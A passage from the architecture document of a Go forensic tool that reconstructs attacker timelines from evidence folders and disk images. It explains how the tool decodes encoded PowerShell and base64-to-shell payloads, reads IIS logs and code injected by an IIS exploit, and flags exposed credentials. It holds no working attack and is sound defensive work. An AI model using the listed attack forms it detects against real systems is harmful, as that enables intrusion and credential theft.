# Architecture

One sentence governs the rest: **one package owns all reading of evidence, from a folder or from
the volumes of an image, the packages that reason about evidence touch no file, and every static
table is a data file validated at load.** A second governs what a run holds: **a file is opened
when it is needed and let go of when it is read, and what is read from it is kept in the
database of the run, not in memory.**

## 1. Packages

| Package | Concern |
| --- | --- |
| `cmd/slopmop` | builds the application, runs it, maps the result to an exit code |
| `internal/cli` | the grammar: options, verbs, the words after a verb, dispatch, generated help; knows no verb |
| `internal/command` | the verbs: declares them in `commands.json`, binds each to its implementation, and saves the output |
| `internal/render` | writes the report as plain lines, Markdown and HTML, with a group of entries as a table or as a line of blocks, and a table in the default, wide, quiet and JSON views and as CSV, of which the saved files use JSON and CSV; escapes evidence text |
| `internal/inventory` | walks the input directory, or the folders of an image that a pattern names, builds one record per file, with the strings of a binary that hold a mark, hands each file over with its text once, and opens a file again when its text is asked for; owns all evidence I/O |
| `internal/store` | keeps what a run reads in a SQLite database: the files, the intents, each indicator and each exposed value; writes what a file holds as the file is read, and reads it back by file, by type and by value, using `schema.sql` |
| `internal/volume` | opens a disk image or a collection through gomount, read-only and in this process, resolves the volumes it holds and reads each as folders and files; `inventory` alone reads through it |
| `internal/evidence` | the file record, where a file of an image lies in it, and its vocabularies (role, note); no I/O |
| `internal/nametime` | reads the timestamp written into a file name; no I/O |
| `internal/parse` | extracts commands, variables and file references from bash, PowerShell, Python and batch scripts, decodes the payloads a file carries encoded, and reads the commands an audit log of Linux or a trace of system calls records |
| `internal/structured` | decodes JSON, XML and HTML reports into their text values and recorded commands using `formats.json` |
| `internal/weblog` | reads the requests a web-server log records: the W3C extended format of IIS, the error log of HTTP.sys and the common and combined formats of Apache httpd and nginx, and says by `reasons.json` which requests HTTP.sys answered itself; no I/O |
| `internal/injection` | reads the code a request path injects into a page the server compiles, as the exploit of CVE-2026-142748 (NemesIIS) writes it, and the commands that code starts, using `injections.json`; no I/O |
| `internal/tactic` | says what a command is by its name, the ATT&CK technique and the tactic that holds it, and ranks each tactic's severity using `tactics.json` |
| `internal/activity` | recognises what a line of evidence does (a role assignment, a mailbox read, a Key Vault secret read) and the tactics of it, using `activities.json` |
| `internal/indicator` | extracts security indicators (IPs, URLs, hashes, CVEs, GUIDs, Microsoft cloud endpoints, OAuth scopes) using `indicators.json` |
| `internal/assess` | turns what a run found into its impacts and the remediation they call for, using `impacts.json` and `actions.json` |
| `internal/exposure` | names what the evidence holds that an attacker can use: usernames, email addresses, passwords and other secrets, tenants, SSH keys, API keys, applications, cloud resources, devices and IP addresses, with whose a secret is and what it is for; decodes a token and what base64 holds; says which hosts are a vendor's; no I/O |
| `internal/intent` | names the intent of a path, by the name of the file, an ARTEX run folder or session name, or a folder, and the frameworks whose form its identifier has; no I/O |
| `internal/tooling` | names the known attack tooling and grey tooling by the addresses that sign their files and by the user agents they send, and holds the names a protocol writes as addresses, using `tools.json`; no I/O |
| `internal/device` | reads how many processors and how much memory the machine has, on Linux, Windows and macOS; changes nothing |
| `internal/parallel` | runs independent pieces of work on every processor; no I/O |
| `internal/progress` | says on the error stream what a run is doing: the stage, how far through it is and the file it has been at for longest |
| `internal/vars` | reads the variables a script sets to a plain value, so a command that names one is shown with what it holds, and the fields of the query of a request a script reads by name, using `fields.json`; no I/O |
| `internal/sift` | reads an expression when it is loaded and says where in a text it is worth running: the texts every match holds and the bytes a match is made of; turns round an expression that is read from the end of a text; no I/O |
| `internal/mitre` | holds the identifiers, names and mitigation links of MITRE ATT&CK and MITRE ATLAS in `catalogue.json`, and gives an ATT&CK technique its tactics and its ATLAS techniques |
| `internal/intel` | matches extracted indicators against an operator-supplied watchlist: a JSON array or a STIX 2.1 bundle; an entry that is an address range matches every address inside it |
| `internal/trace` | reconstructs the timeline from scripts and outputs: reads each file by itself for its tools, its tactics, its activities and its indicators, then orders the files and links each script to its outputs; reads a web-server log by its requests, dates what they show by the time of each, and ties a request to the files it uses; reads the code a request injects and a file holds, and ties the two |
| `internal/evidencetest` | embeds the fixtures and copies one into a temporary folder for a test |
| `internal/golden` | compares test output with a golden file; owns the `-update` flag |

Imports run one way:

```text
cmd/slopmop -> cli, command, render
command     -> cli, render, inventory, trace, store, assess, exposure, mitre, activity,
               indicator, injection, intel, intent, structured, tactic, tooling, weblog,
               evidence, parallel, device, progress, vars
trace       -> parse, structured, weblog, injection, tactic, activity, indicator, intel,
               tooling, vars, evidence, parallel
inventory   -> evidence -> nametime
inventory   -> volume, parallel
activity    -> vars, parallel, sift
exposure    -> vars, sift
assess      -> tactic
intel       -> indicator
indicator   -> parallel, sift
parse       -> parallel, sift
progress    -> render
```

`cli`, `render`, `structured`, `weblog`, `injection`, `tactic`, `intent`, `tooling`, `mitre`,
`nametime`, `parallel`, `device`, `vars`, `sift`, `store` and `volume` import no other internal package. `evidencetest` and `golden` are imported by tests only.

Two packages import another module. `volume` imports
[gomount](https://github.com/Get-Sybers/gomount), with the readers of NTFS and of EWF images it
is built on. `store` imports
[modernc.org/sqlite](https://pkg.go.dev/modernc.org/sqlite), SQLite as Go code, so the build
stays `CGO_ENABLED=0`. Every other package uses the standard library alone.

## 2. Data files

| File | Declares | Checked at load |
| --- | --- | --- |
| `internal/inventory/roles.json` | each role's summary, extensions and shebang patterns | the roles are `script`, `output`, `other` in that order; extensions are lower-case, dotted and in one role; patterns compile; `other` takes neither |
| `internal/command/commands.json` | the usage line, the options, the verbs with their sections, hints and saved files, the columns of each class, and the entities of the `finding` class: the columns that list what a finding names, each with the labels of the targets, the kinds of exposure and the indicator types it holds, and the patterns that find a value by how a command writes it, with what writes the value from their groups | names, hints and summaries present and unique; a verb names only declared options; columns pass the table check; a saved file is a file name of its own; a saved report names a format that has a writer, once; a saved table names a format that has a writer; every declared verb and section has an implementation and every implementation a declaration; a row fills exactly the declared columns; an entity is a column of the `finding` class, named once, and reads a label, a kind of exposure or an indicator type that its table declares and no other entity reads; a pattern of an entity compiles, and its value names groups of the pattern and nothing else |
| `internal/tactic/tactics.json` | the tactics, from Reconnaissance to Impact, the severity of each and its ATT&CK and ATLAS identifiers; under `techniques`, its commands by the ATT&CK techniques each one is; under `commands`, its commands whose technique is not named | every tactic has a name, a severity of `low`, `medium` or `high`, both identifiers and at least one command; a technique has a name and a command; a command stands once under a technique, and under no technique in one tactic at most and in none that files it under one; `command` rejects an identifier the catalogue lacks and a technique that ATT&CK does not file under the tactic |
| `internal/activity/activities.json` | each activity's name, tactics, ATT&CK techniques and patterns, the contexts some patterns need, the name of the file others count in, the subjects a matching line acts on, the patterns of a record of connections that count only together, within a window of time where they name one, whether the activity is one of the requests a server refused, and how the subjects of a label are listed: what heads their column, which labels stand beside them, whether they stand after the activities that acted on them, or that the label is an actor, whose subject did the act and is no target | names are present and unique; every activity has a tactic, an ATT&CK technique and a pattern or a spread; `command` rejects a technique the catalogue lacks, a technique ATT&CK files under none of the tactics of its activity, and a tactic ATT&CK files none of the techniques of its activity under; paths go with a known context or with a file, not both, and the expression of a file compiles; every pattern compiles and the literal it is found by holds no line break; a subject has a label and a pattern with one group; a spread has a pattern and a least of two or more, and each of its patterns the groups `to` and `at`, the group `in` or none, and no other; a label that is listed has a column and stands beside labels that subjects carry, and an actor has neither and does not stand after; `command` rejects a tactic that `tactics.json` lacks |
| `internal/assess/impacts.json` | each impact's name, severity and statement, what triggers it, the indicator types to list as affected and the kinds of exposure it concerns | names are present and unique; a statement and a severity of `low`, `medium` or `high`; something triggers each; `command` rejects an activity, a tactic, an indicator type or a kind of exposure the other tables lack |
| `internal/assess/actions.json` | each remediation's name, priority and text, and what triggers it | as for an impact |
| `internal/exposure/exposures.json` | the services a value can be of, with their hosts; the hosts of vendors that are no target; the claims of a JSON web token that are read; under `placeholder`, what stands where a secret would and is none; and each kind of exposure: its title, its severity, whether it is a secret, an account or a credential, the field names and endings that hold it and the names that end so and do not, the indicator types that are of it, what a value must and must not look like, its patterns, and the order of the columns of its group in the report; under `accounts`, what collecting an account shows by its shape: an activity and its ATT&CK technique for how an account stands on a line, for the account itself, or for an account of a service; and, under `identifiers`, what an identifier that an output holds shows: an activity and its technique for a security identifier of an authority and a relative identifier, or for a name beside its relative identifier, and whether the identifier is of a group | names, titles and severities present and unique; a kind is an account or a credential, not both; a field name is lower-case letters and digits and in one kind; an ending has three characters or more; an indicator type is in one kind and `command` rejects one that `indicators.json` lacks; every expression compiles; a pattern has a group named `value` and a lower-case text a line must hold; a host is lower case and a vendor is listed once; a token names the claims of its owner, its audience and what is shown, or none at all; `command` rejects an order of columns that does not name each column of a group once; `command` rejects a severity that is not `low`, `medium` or `high`; a shape has an activity and a technique, an activity has one technique, a line names where its account stands, and the shape of an identifier names the identifier it finds and a lower-case text its line must hold; `command` rejects an activity that `activities.json` names, and a technique that the catalogue lacks or files under no tactic of `tactics.json` |
| `internal/tooling/tools.json` | the known tools, each with its name, whether it is grey tooling, its identifier among the software of ATT&CK, the command `tactics.json` files it under, the addresses that sign its files, and under `agents` the texts that a user agent it sends by default holds; and, under `protocols`, the names a protocol writes as addresses | a tool has a name of its own, whatever its case, and addresses or agents or both: one of the two names it; an identifier of ATT&CK is `S` and four digits and is given once; a command is in lower case and is given once; an address is in lower case, of the shape the `Email` indicator finds, and once in its tool; an agent is in lower case, holds no control character and no white space at either end, is 1 to 64 bytes and is given once in the table; a protocol has a name of its own and names, each an address in lower case, given once and signing no tool; `command` rejects a command that `tactics.json` does not file |
| `internal/intent/paths.json` | the rules that find an intent in a path, in the order they are tried, and the names that are none; under `forms`, each framework by its name and the expression its identifiers match | a rule has a name of its own and a pattern that compiles with a group named `id` and no group but `id` and `task`; a rejected name is present once; there is a form, and a form has a name of its own and an expression that compiles, is anchored at the start and at the end of the identifier and has no capturing group |
| `internal/vars/fields.json` | how a script reads a field of the query of a request by its name: a pattern for each language, by the name of the language | a language has a name of its own and a pattern that compiles, with the group `name` and no other |
| `internal/weblog/reasons.json` | under `refused`, the reasons by which HTTP.sys says in its error log that it answered a request itself, so that no application read it | there is a reason; a reason is not empty, holds no space and is given once, whatever its case |
| `internal/injection/injections.json` | how injected code is written and read: under `breaks`, each way a line break is written and what it is read as; under `readable`, each way a quotation mark, an apostrophe, a space, `#` and `&` are written; under `forms`, each form of injection by its name, the expression that opens it, the expression of the line that takes up the rest of the path, the expression whose group `page` is the page the server compiles, and the marks a binary that holds the code holds as UTF-16; under `scaffold`, the lines that hold code in place and are no part of what it does; `assigns`, how a statement gives a name a value; `character`, how code writes a character by its number; under `starts`, how code starts a program, each a `call` whose arguments are numbered from one or a `set` of a property, with the place of the program, of the arguments or of both, and `with`, an expression the code holds where the call counts; and under `takes`, how code reads a field of the request and where the field is from | what is written and what it is read as are present, and a way is given once; there is a form, and a form has a name of its own, an opening and a closing with no group, a page with the group `page` alone and marks of two characters or more, each once; there is a line of `scaffold`; `assigns` has the groups `name` and `value` and may have `adds`; `character` has the group `code` alone; there is a start, each a `call` or a `set` and not both, with a place for the program, for the arguments or for both, each its own, and a `set` gives one of them as 1; there is a take, each with where it is from and a pattern with no group but `name`; every expression compiles |
| `internal/mitre/catalogue.json` | for ATT&CK and for ATLAS: the version, the tactics, the mitigations with a one-sentence summary, and each technique's name, tactics and mitigations | a version, tactics, techniques and mitigations are present; a technique names only tactics and mitigations that are listed |
| `internal/mitre/analogues.json` | the ATLAS technique that stands for an ATT&CK technique which no technique of ATLAS refers to | both techniques are in the catalogue; a pair says nothing the catalogue says already, of the technique or of the technique it is a part of, and stands once |
| `internal/indicator/indicators.json` | indicator types and their regex patterns, with what a match must not follow on its line and what must not follow it | every entry has a type and a pattern; every expression compiles |
| `internal/store/schema.sql` | the tables of the database of a run, their columns and the index of the indicators by type and value | the database takes it when it is made; a test writes and reads every table |
| `internal/structured/formats.json` | the extensions of each structured format, the field names that hold a command, and the HTML elements that hold a command, are kept verbatim or are dropped | the formats are `json`, `xml`, `html` in that order; extensions are lower-case, dotted and in one format; names are lower-case letters and digits, listed once, and an element is in one list |

All are embedded with `go:embed`, and each JSON file is decoded strictly: an unknown field or
trailing data is an error.

`internal/render/readout.html.tmpl` is the page of the HTML report, its markup and its style. It
is embedded too, and `html/template` escapes every text that is written into it.

## 3. Reading evidence

The tool keeps no state from one run to the next: every run names its input directory with
`-inputdir`, and reads no output of an earlier run. It writes to standard output, standard error
and the output folder, which is never inside the input directory.

A run uses every processor, and its output does not depend on how many there are: each piece of
work writes only its own result, and the results are taken in a fixed order.

- The files are analysed apart from one another: a file is read, analysed and let go of in one
  visit, and no visit needs another file.
- A text of 16 KB or more is searched for each indicator pattern and each activity apart. A
  pattern whose matches cannot cross a line is searched in pieces of about 256 KB that end on a
  line break; `sift` reads that from the pattern itself, and the whole text is searched otherwise.
- The saved files are made apart from one another. A table is written one row at a time, so its
  size does not add to the memory a run holds.
- A saved file is written as `<name>.part` and takes its name when every file is complete. A run
  that fails removes the parts, so the output folder holds no file half written.
- The output folder is opened as a root (`os.OpenRoot`), as the input directory is, and every
  saved file is made, named and removed through it, so no path leads a write outside the folder.
  What stands under the name of a part is removed before the part is made, and the part is made
  only if nothing stands there: a symbolic or a hard link under that name is never written
  through. A test runs the built command with the evidence, the folder it runs in, the home
  folder and the folder for temporary files watched, and fails when any of them changes.
- `-cores` sets how many processors a run uses, as a percentage of those of the machine, and
  `-memory` a limit on its memory, as a percentage of that of the machine. Without `-memory` the
  limit is 75 percent.
- The memory of the machine is `MemTotal` of `/proc/meminfo` on Linux, or the limit of the control
  group when that is less; `GlobalMemoryStatusEx` on Windows; `hw.memsize` on macOS. Elsewhere it
  is not known: no limit is set, and `-memory` is refused.
- The limit is the soft limit of the Go runtime: the collector frees memory sooner as the run
  nears it, and a run that must hold more still does. `GOMAXPROCS` and `GOMEMLIMIT` in the
  environment are kept when the options are not given.

- A run has five stages: reading the folder, analysing the files, gathering what the files hold,
  assembling the report and saving it. `command` tells `progress` when each begins. The first
  lists the files and opens none. `inventory` is handed a function that it calls as work on a
  file begins and again when it is done, and knows nothing of who listens. A file counts as
  analysed when its one visit is done.
- A file name on the line is escaped and cut to fit 79 columns, keeping its end.

- The input directory is opened as a root (`os.OpenRoot`) and every file is opened through it read-only, so
  no path leads outside the folder.
- Only regular files are listed. Symbolic links and special files are skipped without being
  opened. Hidden files are listed.
- A read takes a scope: a depth, a window of time and a function to tell of each file. The window
  is applied when the folder has been walked and before a file is opened: the time in the name
  is read from the name, and the time a file was last modified from its directory entry.
  `Result.Outside` counts the files outside it.
- A file whose entries each carry a time of their own is in the window by them, not by its own
  time: `Scope.Dated` says which files are such, and `command` gives it `trace.IsWebLog`. Of a
  file whose time is outside the window the first 64 KiB are read and judged by their whole
  lines. One that is no such file costs no more reading and is not hashed. One that is such a
  file is read whole and judged again, so a file that only opens as one is left out.
- `evidence.File.Time` is the one definition of the time of a file, and `Within` of whether it is
  in a window; the timeline and the reading use them.
- A file is read with its creation time, where its file system records one: Windows and macOS
  give it with the rest of what is known of a file, and Linux gives it to `statx`, which is
  called on the open file. `evidence.File.Made` is when a file was made: its creation time,
  unless that is after its last change, which is the mark of a copy; then, and where none is
  recorded, it is `Time`. The intents use it.
- A read takes a depth. At depth 0 only the files directly in the folder are listed and sub-folders
  are skipped. `report` reads at `inventory.MaxDepth`, 16 levels of sub-folder. Each
  sub-folder is opened through the same root. A symbolic link to a folder is not walked, so a walk
  cannot loop or leave the folder.
- A file's path is below the input directory and slash separated. Its role and file-name timestamp
  come from the last element only.
- A sub-folder below the depth, or one that cannot be read, is recorded in `Result.Skipped` and the
  verb reports it as an error after its output is written.
- Each file is read once for its record. That one pass feeds SHA-256, counts the bytes and keeps
  the bytes the text needs. A file over 64 MiB is hashed and noted `oversize`; its text is not kept.
- The same pass looks for the addresses that sign known tools in the bytes of a file, as ASCII and
  as UTF-16 little-endian, whatever their case, at each `@`. The end of each piece that is read is
  read again with the start of the next, so an address that two pieces split is found. A file
  whose text is not read, a binary or a file over 64 MiB, keeps those it holds in
  `evidence.File.Addresses`; the text of any other file is read for them in the trace.
- A binary of 4 MiB or less is searched for the marks `Scope.Marks` gives, as UTF-16
  little-endian, and `evidence.File.Strings` holds each UTF-16 string that holds one, 16 at most
  and 64 KiB of each. A string of the user strings of a .NET assembly is read whole, by the
  length that stands before it (ECMA-335, II.24.2.4); any other runs as far as its text does:
  Latin, Greek and Cyrillic letters, general punctuation and the full-width forms. `command`
  gives the marks of `injections.json`, so a compiled page gives the path it was compiled for.
- A file that cannot be opened or read is listed with the note `unreadable`.
- Encoding: a byte-order mark decides (UTF-32 LE, UTF-16 LE, UTF-16 BE, UTF-8). Without one, a NUL
  in the first 4,096 bytes means `binary`; otherwise the bytes are UTF-8 with invalid sequences
  replaced. CRLF counts as one line break.
- Lines: the number of line breaks, plus one when non-empty text does not end with one.
- Role: by lower-cased extension. A file no extension claims becomes a script when its text opens
  with a shebang pattern.
- `Scope.Open` and `Scope.OpenImage` list the files and give a `Source`. `Source.Each` reads each
  file once, on every processor, and calls a visit with the record of the file and its text; the
  text is not kept past the visit. `Source.Text` opens a file again for its text. `report` reads so.
- `Read` lists the records and keeps no text. `ReadAll` and `ReadImage` hold the text of every
  file at once; the tests use them.

### What a run holds

A run holds one file at a time for each processor, and what it read from the files it has let go
of is in its database. The memory of a run follows the files it is reading and what it found,
not how much evidence there is.

- A visit reads one file, analyses it and lets go of its text. `trace.Read` gives the reading of
  the file: its step of the timeline, and what the assembly needs to place it. A reading holds
  no part of the text it was read from: each string it keeps is a copy, since a part of a text
  keeps the whole text in memory. A test reads many large files and fails when their readings
  hold their texts.
- What a file holds is written to the database of the run in the same visit: each indicator,
  with whether it follows a `$` and whether it is an element of a Windows path, which only the
  text says, and each value the exposure found. `store.Writer` takes the rows of a file from
  any processor and writes them on one goroutine, in one transaction.
- The database is SQLite, in the output folder, under the name `knowledge.db.run.part` while
  the run writes to it. It keeps no journal and no temporary file: nothing is written beside it.
- `trace.Assemble` orders the readings, links each script to its outputs and ties the requests
  of the logs to the files. It reads the requests of one log at a time, by opening the log
  again, and lets go of them before the next.
- The steps that follow read what the files hold out of the database, a file at a time in the
  order of the timeline: the exposure, the targets and what a line of evidence names. The
  summary counts the different indicators by a query, and an impact asks for the values of the
  files that show it.
- A step that needs a line of a file opens the file again: a script line a target is quoted
  from, an output line that names an account, the lines of evidence a finding keeps. Each such
  step takes its lines a file at a time and holds one file.
- A source holds the texts it read last, 128 MiB of them at most, so a file asked for again soon
  is not opened again. A run of a small folder opens each file once. A run that holds no text
  saves the same files, byte for byte, and a test runs both.
- The finding of an indicator is not held: `findings.csv` and `findings.json` are written from
  a query that gives each different value with every place it stands, by type and then by
  value, in the order of the table. The findings of the other kinds are held, and stand around
  them by severity.
- What is held to the end is what the report is made from: a step for each file, each exposed
  value and each target once, and the rows of the report.
- When the tables are written, the database is packed into `knowledge.db.part`, every table in
  the order of its rows, and takes its name with the other saved files. The packed file is the
  same for the same rows, whatever order the processors wrote them in.
- Where the output folder takes no file, the run holds the database in memory, so the report
  still prints, and the command fails after it, as it does when a save fails. A run that is not
  saved leaves no database.
- `files` and `intents` are written when the timeline is assembled: each file with its step and
  its intent, and each intent with its number, its task and the frameworks whose form its
  identifier has. The [output schema](02-Output-Schema.md) sets out every table.

### Images

`-m` names a disk image or a UAC collection, and `-inputdir` then names folders in it.
`inventory` reads a folder of this system and a folder of a volume through one interface: what a
folder lists, and a file opened to be read. Everything after the read is the same for both.

- `volume.Open` opens the image with the packages of gomount and resolves its stack as gomount
  does: a collection, else a file system over the whole disk, else the partitions, each of which
  may be a physical volume of LVM2 or an APFS container, then the logical volumes. gomount
  resolves the stack in its `main` package, which cannot be imported, so `volume` holds the same
  steps over the packages that can.
- The image is opened read-only and nothing is mounted: no FUSE, no loop device, no driver of
  the kernel and no privilege. Of gomount only the packages that read are linked; `vfile`,
  `userns` and `ntfs3g`, which mount, are not. The build stays `CGO_ENABLED=0`.
- NTFS is read through `ntfsfs` of gomount and every other file system through its `fsx.FS`;
  `volume` gives both as one `Volume` with `List`, `Stat` and `Open`.
- The readers of an image are not all safe for two reads at once, and every volume shares the
  image. `volume` makes one read of an image at a time; a file is hashed and decoded on its own
  goroutine as before, between the reads.
- A fault inside a reader of gomount is caught and given as an error of the volume or of the
  file: an image is evidence, and what it holds does not stop the run.
- A file or a folder of an NTFS volume whose record cannot be read is an `Entry` marked `Lost`:
  its name and its kind are what its folder says. `inventory` lists such a file as `unreadable`,
  has such a folder among the skipped, and counts both in `Volume.Lost`; `report` fails after its
  output is written when a volume has any. A folder whose index cannot be read whole is among the
  skipped, and what could be read of it is read.
- A file of an NTFS volume that has several names is listed under each. A name that would lead out
  of its folder, as `..\..\a`, is listed with `_` for what is special in it and the number of its
  record behind it, as `.._.._a#25`.
- The readers of ext4, XFS and APFS in gomount leave an entry they cannot read out of a listing
  in the same way, and give no other means to see what a folder names. Such an entry of
  those file systems is not listed and not counted.
- `Scope.ReadImage` finds the folders a pattern names in each volume, without regard to case,
  and walks each as a folder is walked. A name an image gives that is no single part of a path
  is left out, a name a folder lists twice is read once, and a folder a volume lists under two
  names is walked once.
- `Result.Volumes` holds every volume: its place, its file system, how many folders of it were
  read and why it was not. A volume of no known file system is none of the failures; one that
  is known and cannot be read is, and `report` says so after its output is written.
- `evidence.File.Origin` holds where a file lies: the image, the volume, the path in the volume
  and the inode or the record of the master file table. `Created`, `Modified`, `Changed` and
  `Accessed` are the times the volume keeps.
- `evidence.File.Time` places a file of an image that was made after it was last modified when
  it was made: it was brought to the volume. `Made` takes the creation time of a file of an
  image whether it is before the last change or after it. A file of a folder is as before.
- The path of a file of an image is whole, so the intents are read from it alone, and the last
  folders of the path to the input folder are not put before it.

## 4. Where an expression is run

Running an expression over a text is the dearest thing a run does, and looking for a fixed text or
for a run of bytes is far cheaper. `sift.Read` reads each expression once, when its table is
loaded, and says what every match of it promises. The search then runs the expression only where
a match can be, and finds what a search of the whole text finds.

- The needed texts are read from the literals of the expression, in lower case: every match holds
  one text of each set. A sequence gives a set for each literal, and literals side by side are one
  text. A choice gives one set, the longest of each branch together.
- The shape is the bytes a match is made of and the fewest bytes it has, when the expression takes
  no byte at all: a match then lies inside one run of such bytes.
- A text that holds none of the texts an expression needs is not searched for it at all.
- An indicator whose needed text has three bytes or more is run on the places that hold it: the
  run of bytes around the text, or its line. An indicator with no such text is run on each run of
  the bytes it is made of that is long enough. A run is handed over with one byte either side, so
  a word boundary reads as it does in the text. No indicator is run on every line, and a test
  fails when one would be.
- What an indicator must not follow is an expression that ends where the match begins. `sift`
  turns it round when the table is loaded, and it is run from the match backwards over the 48
  bytes before it on its line: from one place, where the expression as written is tried from
  each of them.
- An activity is run on the lines that hold one of its literals and a text of every other set.
  The literals of every pattern of the table are looked for in one pass over a text, and each
  pattern then reads the lines of its own, where a pass for each literal reads the text once for
  every one of them.
- A pattern of `exposures.json` is run on the lines that hold one of the texts the table names for
  it and a text of every set the expression itself promises. The lines are found by one search of
  the whole text for each text. A line is read for `KEY: value` pairs only when its letters and
  digits hold a key or an ending of some kind.
- A variable is read only from a line that holds an equals sign after nothing but a name.
- An encoded payload is searched for only in a text that holds what its form needs. The option
  `-EncodedCommand` is found by its hyphen, and what stands before the hyphen is checked apart.
- An expression that ignores case reads the long s and the Kelvin sign as `s` and `k`, which a
  text in lower case does not show. A line that holds either is searched without the needed texts.

## 5. File-name timestamps

`nametime.Read` tries a date and time, then a 10-digit Unix epoch between 1500000000 and
1999999999 (three more digits are read as milliseconds and dropped), then a date. Each rule looks
at its first match only, a stamp never touches another digit, and an impossible calendar date
abandons its rule. A date and time without `Z` is marked local: the name does not state its zone.

## 6. Structured outputs

The trace decodes an output whose extension `formats.json` claims before it looks for indicators
and commands. A script is never decoded this way.

- JSON: every document in the file is read, so JSON Lines is read whole. Each string value and each
  object key is a text value, with its escapes decoded. A key that stands twice in an object gives
  both its values.
- XML: character data, CDATA, attribute values, comments, processing instructions and document
  types are text values, with entities decoded. No external entity or document type definition is
  resolved.
- HTML: tags are stripped. Text, attribute values and comments are text values, with entities
  decoded. An address in angle brackets, as `<bob@corp.example>`, is no tag and is text. The body
  of `script` is kept verbatim and the body of `style` is dropped.
- Indicators are extracted from the text values, one per line, so an escaped URL or path is matched
  in its decoded form.
- A command is the text under a command field (a JSON key, an XML element or an XML attribute, with
  case and every character but a letter or a digit ignored) or inside an HTML command element. A
  JSON list whose strings hold no space is one argument vector; otherwise each string is a command
  line.
- The command fields are those of Sysmon and Defender process events, and of Falco and auditd
  records on Linux: `proc.cmdline`, `proc.pcmdline` and `proctitle`.
- A command is parsed as PowerShell when it holds a `Verb-Noun` cmdlet or names `powershell` or
  `pwsh`, as a cmd.exe line when it holds a drive path, a UNC path, an `.exe`, a `%NAME%` or a
  slash switch, and as bash otherwise. Its tools, tactics and transforms fill the file's row of
  the trace. A structured output is not a turn and links no output.
- A JSON or XML file that is not well formed is read as plain text. HTML is decoded whatever its form.
- A preservation file of ASP.NET, `.compiled`, is XML: `PreservationFileWriter` writes the element
  `preserve` with the attributes `virtualPath` and `assembly` and an element `filedep` for each
  file the page depends on (`System.Web/Compilation/PreservationFileWriter.cs:45-53,96-100` and
  `BuildResult.cs:578` of `microsoft/referencesource` at `ec9fa9a`). It is read by its values,
  so a path it holds stands with its entities decoded.

## 7. Windows command lines

`parse.ExtractBatch` reads a `.bat` or `.cmd` file, and the PowerShell parser hands it every
native command it meets: a bare name at the start of a statement, after the call operator, on the
right of an assignment or inside a script block, the target of `Start-Process` and the arguments
of `Process.Start`. A cmdlet is recognised by its Verb-Noun shape instead.

- A command that launches another is followed, four levels deep: `cmd /c`, an inline
  `powershell -Command`, `schtasks /tr`, `forfiles /c`, `wmic process call create`, `start`,
  `call`, and the body of `if` and `for`.
- A here-string and a block comment in a PowerShell script hold data and prose, so no command is
  read from them.
- `certutil -decode`, `-encode`, `-decodehex` and `-encodehex` are transforms.
- A word that ends in `.exe` is a tool unless it is part of an address, the file an output option
  names, or a path built from a variable that the call operator does not run.
- A `.bat` file is a script. A `.cmd` file keeps the output role of `roles.json` and is parsed as
  a batch file all the same.

## 8. Shell command lines

`parse.ExtractBash` reads a shell script one statement at a time. The tool of a statement is its
first word that is not an assignment, a redirection, an option or a wrapper such as `sudo`,
`nohup`, `timeout`, `doas` or `xargs`. What an option of a wrapper takes, as the user after
`sudo -u`, is no tool. A name in quotes or with an escaped letter is the name the shell reads.

- A command that launches another is followed, four levels deep: the string after `-c` of `sh`,
  `bash`, `zsh`, `dash`, `ksh`, `ash` and `su`, the arguments of `eval`, the remote command of
  `ssh`, the command of `find -exec`, what follows `--` or the container name of `kubectl exec`,
  `docker exec` and `podman exec`, and the statements of `python -c`.
- A subshell `( ... )` and a group `{ ...; }` are read as the commands they hold, with or without
  a redirection after the closing bracket.
- The commands inside `$( ... )` and backticks are read. The substitution itself is no word of
  the outer command, so an address in it is not taken for a tool. `$(( ... ))` is arithmetic, and
  single quotes hold text.

## 9. Encoded payloads and recorded commands

`parse.Decoded` reads what a file carries encoded, and nothing is run: the argument of a
PowerShell `-EncodedCommand`, in any of its abbreviations, a Base64 literal handed to
`FromBase64String` or `b64decode`, a Base64 literal that `echo`, `printf` or a here-string
feeds to `base64 -d`, and a Base64 literal of 24 characters or more, in any of the quotes of
JavaScript, handed to `atob`. A payload is kept when nearly all of it is printable text.

- The commands of an encoded command join the file's tools, and the text of every payload is
  searched for activities and indicators with the rest of the file. A payload piped from
  `base64 -d` into a shell is parsed as shell commands.
- Two layers are read: a payload that carries an encoded command is decoded once more.
- A payload over 1 MiB of Base64 is left alone, and a file yields at most 32 payloads.

A file that is no script can hold the commands a sensor recorded. `parse.Audited` reads an audit
log of Linux: the arguments of an `EXECVE` record, the command of a `USER_CMD` record, and the
title of a `PROCTITLE` record whose event has no `EXECVE` record. `parse.Traced` reads the
`execve` calls of an `strace` output that did not fail.

- An argument auditd writes in hexadecimal is decoded, one it cuts into pieces is put together,
  and the form `ausearch -i` prints is read as well.
- A recorded command is read as a command line of a script is: its tool joins the file's tools,
  and its text is searched for activities with the rest of the file.
- A script that quotes a record ran none of its commands, so none is read from a script.
- A file yields at most 20,000 recorded commands of each kind, and 4 MiB of them.

## 10. Web-server logs

`weblog.Read` reads the requests of a text that is the access log of a web server, and nothing
is run. It reads the W3C extended format IIS writes, the error log HTTP.sys writes, and the
common and the combined formats Apache httpd and nginx write. A text it does not recognise is no
log, and `Read` returns false.

- **W3C extended.** A line that begins with `#` is a directive. A `#Fields:` directive names the
  fields of the lines after it, and a later one replaces it. A line is a request when it has as
  many fields as the latest `#Fields:` names, split at the space alone. `date`, `time`, `c-ip`,
  `cs-username`, `cs-method`, `cs-uri-stem`, `cs-uri-query`, `sc-status`, `cs(User-Agent)` and
  `cs(Referer)`, or `cs(Referrer)`, are read by name wherever they stand, and a field that is
  absent leaves its value empty. The time is UTC.
- The server writes a space as `+`. In the user, the user agent and the referer `+` reads as a
  space.
- **The error log of HTTP.sys.** HTTP.sys answers some requests itself and logs them in
  `HTTPERR`, where IIS never sees them: an error response to a client, a connection it timed
  out, and a request a worker process left behind
  (`desktop-src/Http/types-of-errors-logged-by-the-http-server-api.md:21-23` of
  `MicrosoftDocs/win32` at `bc82a65`). Its fields stand in a fixed order: date, time, client and
  its port, server and its port, version, method, target, status, site and reason, the last
  never empty; a field HTTP.sys has no value for is `-`, and a space inside a field is `+`
  (`format-of-the-http-server-api-error-logs.md:13,20-33`). The target is the path and, after
  `?`, the query (`:30`).
- A text with no directive is such a log when each line has those twelve fields: a date and a
  time, two addresses with their ports, a version that begins `HTTP/` or is `-`, and a status of
  three digits or `-`. A later server writes the queue after the
  reason, and the stream before the status, so a line has twelve, thirteen or fourteen fields
